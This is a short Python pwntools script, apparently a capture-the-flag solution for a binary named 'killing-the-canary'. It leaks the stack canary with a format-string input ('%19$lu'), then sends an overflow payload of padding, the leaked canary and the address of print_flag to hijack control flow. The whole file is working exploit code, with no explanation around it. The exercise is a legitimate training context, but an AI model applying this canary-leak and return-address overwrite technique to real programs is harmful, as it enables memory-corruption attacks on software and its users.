#!/usr/bin/env python3
import re
from pwn import *

exe = ELF("./killing-the-canary")

r = process([exe.path])
# gdb.attach(r)

r.recvuntil(b"What's your name? ")
r.sendline(b"%19$lu")

val = r.recvuntil(b"What's your message? ")
# log.info(val)
canary = int(re.match(b"Hello, ([0-9]+)\n!.*", val).groups()[0])
log.info(f"Canary: {canary:x}")

win = exe.symbols['print_flag']
# log.info(hex(win))

payload = b"1"*(72) + p64(canary) + b"2"*8+p64(win)
r.sendline(payload)

r.recvline()
r.interactive()